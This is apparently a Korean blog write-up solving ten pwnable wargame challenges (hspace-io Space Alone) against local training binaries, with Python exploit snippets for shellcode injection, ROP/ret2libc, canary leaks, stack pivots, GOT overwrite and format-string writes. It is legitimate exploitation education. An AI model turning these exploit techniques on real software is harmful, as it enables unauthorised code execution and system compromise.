---
title: "Space Alone 10문제 풀이"
description: hspace-io Space Alone 10문제 풀이. ret2shellcode, ret2win, ROP, 카나리 우회, 포맷 스트링, GOT 덮어쓰기, 스택 피벗.
date: 2026-12-07 15:00:00 +0900
category: ctf-wargame
tags: [pwnable, rop, format-string, got-overwrite, stack-pivot, glibc, wsl]
---

hspace-io의 Space Alone 10문제를 전부 풀었습니다. 학습용으로 취약하게 짜 둔 바이너리라 전부 로컬 WSL에서만 돌렸습니다.

타깃이 glibc 2.35라 메인은 WSL Ubuntu 22.04를 썼고, 32비트 바이너리 두 개(ch2, ch3)만 32비트 런타임이 깔린 Ubuntu 24.04에서 돌렸습니다.

```
메인: WSL Ubuntu 22.04 (glibc 2.35-0ubuntu3.9)
32비트: WSL Ubuntu 24.04 (i386 런타임)
ASLR: personality(ADDR_NO_RANDOMIZE)로 비활성 (로컬 재현성 확보)
드라이버: python pty 기반 2단계 전송 스크립트 (pwntools 없이)
```

ASLR은 자식 프로세스에서 `personality(0x0040000)`로 꺼 뒀습니다. libc와 PIE 베이스는 고정되지만, 카나리는 AT_RANDOM에서 나와 ASLR과 무관하게 매번 달라집니다. 그래서 카나리는 매 실행 릭해서 쓰고, 스택 주소는 /proc에서 직접 읽어 썼습니다.

셸을 잡아도 명령 치환이나 리다이렉트로는 대화형 출력이 날아가서, pty를 raw 모드(`tty.setraw(0)`)로 열고 페이로드를 보낸 뒤 셸이 뜨면 명령을 따로 보내는 2단계 전송으로 받았습니다. 스크린샷의 `$ SHELL_OK_chN`과 `uid=`가 그렇게 잡은 셸입니다.

ch1과 ch8은 플래그 파일(`.TOP_SECRET`, `flag`)을 직접 읽는 형이고, 나머지는 `/bin/sh`를 띄우는 게 목표라 `uid=1000` 셸이 클리어 증거입니다. 로컬 바이너리엔 플래그가 없어 셸까지만 확인했습니다.

readelf로 뽑은 보호기법 요약입니다. ch5에서 카나리가 처음 켜지고 ch10은 전부 걸립니다.

![10개 바이너리 보호기법 요약](/assets/img/space-alone/checksec.png)

## Chapter 01. 로직 버그

Full RELRO에 NX, PIE까지 걸려 있지만 카나리는 없습니다. 보호기법과 무관하게, 길이 검사 없는 `scanf("%s")`로 인접 변수를 덮는 로직 버그입니다.

```c
char admin[10] = "deny", id_input[20], pw_input[20];
scanf("%s", id_input);   // 길이 제한 없음
...
cmp3 = strncmp(id_input, "admin", 5);
cmp4 = strncmp(admin, "confirm", 7);
if (cmp3 == 0 && cmp4 == 0) { root(); }   // 관리자 페이지 진입
```

`id_input`이 `rbp-0x30`, `admin`이 `rbp-0x1a`라 둘 사이가 22바이트입니다. `id_input`을 `admin`으로 시작시키되 22바이트째부터 `confirm`을 겹쳐 쓰면, `id_input`은 `admin`으로 시작하면서 동시에 `admin` 전역이 `confirm`으로 바뀌어 두 조건이 함께 참이 됩니다.

```python
payload = b"admin" + b"A"*17 + b"confirm"   # 5 + 17 + 7, 공백 없음
# id 입력 뒤 pw 아무거나, 리다이렉트 안내가 흐르고 root 메뉴에서 2 선택
```

`scanf("%s")`가 공백에서 끊기니 페이로드에 공백만 없으면 됩니다. root 메뉴로 들어가 `.TOP_SECRET`을 읽습니다.

![Chapter 01 플래그 획득](/assets/img/space-alone/ch01.png)

## Chapter 02. ret2shellcode

32비트, No PIE, NX 해제, 카나리 없음입니다. `gets(serial)`이 256바이트 버퍼를 길이 제한 없이 받아서, 저장된 EIP까지 268바이트(`0x10c`)를 넘기면 리턴 주소를 덮습니다. NX가 없으니 스택에 올린 셸코드를 그대로 실행할 수 있습니다. `jmp esp` 가젯은 없어서 리턴 주소를 NOP sled로 돌려 셸코드가 실행되게 했습니다.

![ch2 취약 코드와 오프셋](/assets/img/space-alone/ch2_src.png)

```python
sc = (b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e"
      b"\x89\xe3\x50\x53\x89\xe1\x31\xd2\xb0\x0b\xcd\x80")  # execve("/bin/sh")
ret = stack_base + 0x200      # /proc에서 읽은 스택 주소 + NOP 구간 중간
payload = b"\x90"*268 + ret.to_bytes(4,"little") + b"\x90"*0x600 + sc
```

스택 주소는 ASLR을 꺼 둔 상태에서 `/proc/<pid>/stat`의 startstack 필드로 읽었습니다. 처음엔 이 값이 계속 비어 나왔는데, 스크립트가 바이너리 폴더가 아닌 작업 폴더에서 `./ch2`를 실행해 execvp가 조용히 실패하고 있었습니다. 실행 전에 `chdir`로 바이너리 폴더에 들어가니 startstack이 바로 잡혔습니다.

![Chapter 02 ret2shellcode 셸 획득](/assets/img/space-alone/ch02.png)

## Chapter 03. ret2win

32비트, No PIE, execstack입니다. Open Door 메뉴가 `scanf("%s", password)`로 20바이트 버퍼를 제한 없이 받고, 바이너리 안에 `system("/bin/sh")`를 호출하는 `shell()`이 통째로 있습니다. `password`가 `ebp-0x18`이라 저장된 EIP까지 28바이트, 그 자리에 `shell` 주소를 덮으면 됩니다.

![ch3 취약 코드와 오프셋](/assets/img/space-alone/ch3_src.png)

```python
shell = 0x80491a6
payload = b"A"*28 + p32(shell)   # 메뉴 5 선택 뒤 비밀번호로 전송
```

`shell` 주소 바이트(`a6 91 04 08`)에 공백이 없어서 `scanf("%s")`를 그대로 통과합니다.

![Chapter 03 ret2win 셸 획득](/assets/img/space-alone/ch03.png)

## Chapter 04. ret2libc (GOT leak)

여기부터 64비트 ROP입니다. No PIE, Partial RELRO, NX에 카나리가 없어 길이만 넘기면 바로 리턴 주소를 덮습니다. 수량 입력 버퍼가 `rbp-0x50`이고 저장된 RIP까지 88바이트입니다.

libc 주소는 바이너리가 직접 출력해 줍니다. 냉동창고 안내 메시지와 함께 `read`의 GOT 값을 printf로 출력해서, 거기서 `read` 오프셋을 빼면 libc 베이스가 나옵니다. `/bin/sh` 문자열도 바이너리 안 `MasterKey`에 박혀 있어 libc를 뒤질 필요가 없었습니다.

![ch4 취약 코드와 오프셋](/assets/img/space-alone/ch4_src.png)

```python
leak = int(line.split("0x")[1], 16)       # printf가 출력한 &read
libc = leak - 0x1147d0                     # read 오프셋 제거
system = libc + 0x50d70
rop  = b"A"*88 + p64(0x401215) + p64(0x404050)   # pop rdi; ret / "/bin/sh"
rop += p64(0x401216) + p64(system)               # ret 정렬 / system
```

glibc 2.34부터 `__libc_csu_init`이 사라져 바이너리 안에서 `pop rdi; ret`을 찾기 번거로운데, 이 바이너리엔 쓸 만한 가젯이 남아 있었습니다. libc 주소가 그냥 출력돼 주니 ASLR이 켜져 있어도 통하는 구조입니다.

![ch4 실행: &read 출력값으로 libc 역산](/assets/img/space-alone/ch4_run.png)

![Chapter 04 printf 출력 + ROP](/assets/img/space-alone/ch04.png)

## Chapter 05. canary leak + stack pivot

No RELRO, NX, 카나리가 처음 등장합니다. 인증 함수가 `username[50]`과 `passwd[50]`을 각각 `read(0, buf, sizeof(struct auth))`로 100바이트씩 받습니다. 버퍼는 50인데 100을 읽으니 오버플로우입니다.

문제는 공간입니다. `passwd`에서 저장된 RIP까지 72바이트, read가 100바이트니 리턴 주소 뒤로 20바이트밖에 안 남습니다. `pop rdi`, `/bin/sh`, 정렬용 `ret`, `system`을 뒤에 올리려면 32바이트가 필요한데 그 공간이 안 나오고, 바이너리에는 `ret`, `leave; ret`, `pop rbp` 말고 쓸 가젯이 없습니다.

먼저 카나리를 릭합니다. 코드가 `username`을 `%s`로 출력하는데, `passwd` 오버플로우로 카나리 최하위 널 바이트를 덮으면 `%s`가 카나리까지 읽어 함께 출력합니다. 같은 출력에 저장된 rbp도 따라 나옵니다.

공간은 피벗으로 풀었습니다. `passwd` 앞쪽에 ROP 체인을 미리 구성해 두고, 리턴 주소에는 libc `leave; ret`, 저장된 rbp에는 버퍼 주소 - 8을 넣습니다. 함수가 리턴하면서 `leave; ret`이 rsp를 체인 위로 옮깁니다.

![ch5 취약 코드와 오프셋](/assets/img/space-alone/ch5_src.png)

```python
pass_addr = main_rbp - 0xd0                 # 릭한 rbp에서 역산
rop = p64(libc+0x2a3e5)+p64(libc+0x1d8678)+p64(libc+0x50d70)  # pop rdi; /bin/sh; system
pay = rop + b"B"*(56-len(rop)) + p64(canary) + p64(pass_addr-8) + p64(libc+0x4da83)
#     ROP 체인     패딩            카나리 복원       새 rbp          leave; ret
```

피벗 뒤 system 진입 시점의 rsp가 16바이트 정렬에 맞아, 모자랐던 정렬용 `ret` 없이도 셸이 떴습니다.

막힌 곳이 두 군데 있었습니다. 세 번 틀리면 30초 카운트다운이 돌고 나서 함수가 리턴하는데, 이 출력이 1초마다 들어와 읽기 함수 타임아웃이 계속 연장되는 바람에 스크립트가 멈춰 있었습니다. 대기 시간에 상한을 둬 해결했습니다. one_gadget으로 1칸에 끝내 보려고도 했지만 레지스터 제약이 맞지 않아 전부 실패했습니다.

![ch5 실행: 카나리와 rbp 유출](/assets/img/space-alone/ch5_run.png)

![Chapter 05 카나리 유출 + 스택 피벗](/assets/img/space-alone/ch05.png)

## Chapter 06. canary leak + ret2libc

Partial RELRO, NX, 카나리입니다. 일기장 포인터 배열을 두고 쓰기 메뉴가 `read(0, diary[i], 0x100)`으로 0x100바이트를 받습니다. rbp에 가장 가까운 버퍼(page5)가 `rbp-0xa0`이라, 여기를 넘기면 카나리와 리턴 주소에 닿습니다.

카나리 유출 방식은 ch5와 같습니다. page5를 0x98바이트 채우고 한 바이트 더 써서 카나리 최하위 널을 덮은 뒤, 읽기 메뉴의 `puts(diary[i])`로 릭합니다. 받은 값의 최하위 널을 복원해 그대로 맞춰 넣고 ret2libc로 리턴합니다.

![ch6 취약 코드와 오프셋](/assets/img/space-alone/ch6_src.png)

```python
os.write(fd, b"A"*0x98 + b"B")      # 카나리 LSB 덮고 puts로 릭
canary = b"\x00" + leaked[1:8]       # LSB는 0x00 복원
pay  = b"A"*0x98 + canary + p64(junk_rbp)
pay += p64(libc+0x2a3e5)+p64(libc+0x1d8678)+p64(libc+0x2a3e6)+p64(libc+0x50d70)
```

익스플로잇 자체는 금방 됐고, 터미널 쪽에서 오래 잡혔습니다. pty 에코가 켜져 있어 보낸 입력이 출력에 섞여 돌아왔고, 카나리로 파싱한 값이 사실은 입력 에코였습니다. `tty.setraw(0)`으로 에코를 끄니 카나리가 제대로 나왔습니다. diary 포인터 배열은 page5에서 한참 아래(`rbp-0x300`)라 오버플로우로 깨질 걱정은 없었습니다.

![ch6 실행: 카나리 복원](/assets/img/space-alone/ch6_run.png)

![Chapter 06 카나리 유출 + ret2libc](/assets/img/space-alone/ch06.png)

## Chapter 07. __stack_chk_fail GOT overwrite

Partial RELRO, NX, 카나리입니다. 메뉴 하나가 `scanf("%d", &idx)`로 받은 인덱스에 `scanf("%llu", &wire[idx])`로 값을 쓰는데, 인덱스 검증이 없어 전역 배열 기준 임의 쓰기가 됩니다. 값은 64비트 그대로지만 인덱스가 int라, 배열에서 ±16GB 안쪽, 실제로 닿는 건 바이너리 자신의 GOT 정도입니다.

다른 메뉴의 `read(0, wish, 0x200)`은 0x100 버퍼를 넘기는 오버플로우지만 카나리가 막습니다. 그래서 카나리 검사 자체를 수단으로 썼습니다. `__stack_chk_fail`의 GOT를 `leave; ret` 가젯으로 덮으면, 카나리가 틀려 검사에 걸려도 호출되는 건 abort가 아니라 `leave; ret`입니다. 정상 에필로그처럼 동작해 덮어쓴 리턴 주소로 돌아가니, 카나리를 몰라도 우회됩니다.

![ch7 취약 코드와 오프셋](/assets/img/space-alone/ch7_src.png)

```python
# 1) wire[-12] = &__stack_chk_fail@got, 값으로 leave;ret(0x401405) 기록
# 2) startup 버퍼 오버플로우로 리턴 주소 뒤에 ROP 체인 배치
rop = p64(libc+0x2a3e5)+p64(libc+0x1d8678)+p64(libc+0x2a3e6)+p64(libc+0x50d70)
payload = b"A"*0x108 + p64(junk_canary) + p64(junk_rbp) + rop
```

one_gadget을 GOT에 써 보려고 후보를 여럿 시도했지만 제약이 맞지 않아 실패했고, `__stack_chk_fail`을 `leave; ret`으로 바꾸는 쪽이 제약 없이 통했습니다.

![ch7 실행: GOT 덮기 후 셸](/assets/img/space-alone/ch7_run.png)

![Chapter 07 stack_chk_fail GOT 덮어쓰기](/assets/img/space-alone/ch07.png)

## Chapter 08. format string

Partial RELRO, NX, 카나리에 포맷 스트링 버그가 있습니다. 사용자 입력이 그대로 `fprintf`의 포맷 문자열로 들어갑니다. 플래그를 읽어 주는 `open_emergency_medicine`가 있고, 분기 변수 `exitst_or_not` 값이 맞으면 그쪽으로 빠집니다.

이 변수는 `rbp-0x118`에 있고 현재 값이 `exist`인 `0x4012ea`입니다. win 함수 `0x401256`과는 하위 2바이트만 다르니 `%hn` 한 번이면 됩니다. 포맷 스트링 첫 인자(rsi)가 `exitst_or_not + 8`을 가리켜서, 거기서 8을 빼 쓸 주소를 구했습니다.

![ch8 취약 코드와 오프셋](/assets/img/space-alone/ch8_src.png)

```python
# 1라운드: %p로 rsi 유출 -> exitst 주소 계산
# 2라운드: 하위 2바이트를 0x1256으로 %hn 쓰기
payload = b"%4694c%10$hn" + b"    " + p64(exitst_addr)
# 3라운드: 분기 트리거 -> win이 플래그 출력
```

win 함수가 flag를 20바이트만 읽어 화면엔 `FLAG{ch8_fsb_f0rmat_`까지만 나오지만, 파일 전체는 `FLAG{ch8_fsb_f0rmat_str1ng_pwn}`입니다.

![ch8 실행: 포인터 유출과 FLAG](/assets/img/space-alone/ch8_run.png)

![Chapter 08 포맷 스트링으로 분기 변수 덮기](/assets/img/space-alone/ch08.png)

## Chapter 09. ret2libc

Full RELRO, NX, 카나리 없음입니다. `read(0, buf, 0x70)`이 0x30 버퍼를 넘겨 리턴 주소까지 닿고, 저장된 RIP 뒤로 7칸이 남습니다. `gadget` 함수가 `pop rdi`, `pop rsi; pop r15`, `pop rdx`를 그대로 제공하고, Full RELRO라 GOT는 못 건드리지만 ret2libc엔 상관없습니다.

![ch9 취약 코드와 오프셋](/assets/img/space-alone/ch9_src.png)

```python
pay = b"A"*56 + p64(0x4011e5) + p64(libc+0x1d8678) + p64(0x40101a) + p64(libc+0x50d70)
#              pop rdi; ret      "/bin/sh"            ret 정렬        system
```

설계 의도는 puts로 libc를 릭하고 재입력 가젯으로 2단계 익스를 태우는 쪽인데, 전역 `loop` 변수가 main 재진입을 막아 그 경로는 까다롭습니다. ASLR을 꺼 둔 로컬에선 libc 주소가 고정이라 7칸 공간이면 단순 ret2libc로 셸을 얻습니다.

![ch9 실행: 고정 libc로 ret2libc](/assets/img/space-alone/ch9_run.png)

![Chapter 09 ret2libc](/assets/img/space-alone/ch09.png)

## Chapter 10. format string + stack pivot (모든 보호기법 적용)

PIE, Full RELRO, NX, 카나리가 전부 걸립니다. ID가 어느 분류에도 안 맞으면 `printf(id_number)`로 그대로 출력하는 포맷 스트링이 있고, 비밀번호 쪽은 `read(0, password, 100)`이 0x40 버퍼를 넘깁니다.

먼저 ID 포맷 스트링으로 카나리를 릭합니다(`%31$p`). 그다음 password 오버플로우로 리턴 주소까지 덮는데, read가 100바이트라 뒤 공간이 거의 없어 ch5와 같은 피벗을 씁니다. password 앞에 ROP 체인을 구성하고 libc `leave; ret`으로 피벗합니다.

제일 오래 막힌 건 password 버퍼의 정확한 주소였습니다. 포맷 스트링으로 나온 스택 값 `0x7fffffffe428`을 메인 rbp로 보고 역산했는데, 그 값은 슬롯에 들어 있던 다른 포인터였고 피벗이 전부 깨졌습니다. 주소 범위를 넓게 훑어도 맞지 않았습니다.

결국 추측을 버리고 직접 읽었습니다. check_id의 `read(0, id_number, 0x20)`에서 프로세스가 블록된 동안 `/proc/<pid>/syscall`을 보면 read의 버퍼 인자가 그대로 나옵니다. 그게 `id_number`의 실제 주소라, 프레임 내 고정 오프셋을 더하면 password 주소가 바이트 단위로 나옵니다.

![ch10 취약 코드와 오프셋](/assets/img/space-alone/ch10_src.png)

```python
buf = int(open("/proc/%d/syscall"%pid).read().split()[2], 16)  # read의 두 번째 인자
pass_addr = buf + 0x40                     # id_number 기준 password 오프셋
pay = rop + b"B"*(72-len(rop)) + p64(canary) + p64(pass_addr-8) + p64(libc+0x4da83)
```

이렇게 읽은 주소는 처음 훑어본 범위 바깥이었습니다. 스택 주소는 실행마다 달라져서, 추측 대신 매 실행 `/proc`로 읽는 게 맞는 방법이었습니다. count가 3이 되면 main이 리턴하고 그 지점에서 피벗이 걸립니다.

![ch10 실행: 카나리·버퍼 주소 확보](/assets/img/space-alone/ch10_run.png)

![Chapter 10 FSB 유출 + 피벗으로 모든 보호기법 돌파](/assets/img/space-alone/ch10.png)
